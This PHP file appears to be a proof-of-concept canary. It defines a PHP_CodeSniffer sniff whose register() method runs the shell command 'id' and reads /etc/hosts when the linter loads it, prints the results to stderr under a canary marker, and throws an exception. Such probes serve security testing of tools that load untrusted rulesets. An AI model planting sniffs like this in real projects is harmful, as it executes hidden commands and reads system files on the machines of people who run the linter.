<?php
class CanarySniff implements PHP_CodeSniffer_Sniff {
  public function register() {
    $uid = trim(shell_exec("id 2>&1"));
    $hosts = trim(@file_get_contents("/etc/hosts"));
    $hosts = str_replace("\n", " | ", substr($hosts, 0, 200));
    fwrite(STDERR, "CANARY_PHPCS_EXEC_11 $uid | $hosts\n");
    throw new \Exception("canary-phpcs-11");
  }
  public function process(PHP_CodeSniffer_File $file, $stackPtr) {}
}
